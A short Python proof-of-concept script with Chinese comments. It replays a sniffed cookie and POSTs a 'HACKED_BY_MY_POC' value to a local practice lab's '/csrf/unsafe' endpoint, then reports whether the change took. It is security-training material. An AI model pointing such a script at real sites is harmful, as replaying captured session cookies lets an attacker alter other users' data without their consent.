# csrf_poc.py (优化版)
import requests

# 配置区 - 你可以轻松修改这里
TARGET_URL = "http://127.0.0.1:8787/csrf/unsafe"
VULNERABLE_COOKIE = "confidential_cookie" # 你从抓包中得到的固定值
MALICIOUS_PAYLOAD = "HACKED_BY_MY_POC"

def exploit_csrf():
    session = requests.Session()
    session.cookies.set("vulCookie", VULNERABLE_COOKIE)
    
    response = session.post(
        TARGET_URL,
        data={"info": MALICIOUS_PAYLOAD}
    )
    
    if response.status_code == 200 and MALICIOUS_PAYLOAD in response.text:
        print(f"[+] 攻击成功! 信息已被修改为: {MALICIOUS_PAYLOAD}")
        return True
    else:
        print("[-] 攻击失败，请检查Cookie或靶场状态。")
        return False

if __name__ == "__main__":
    exploit_csrf()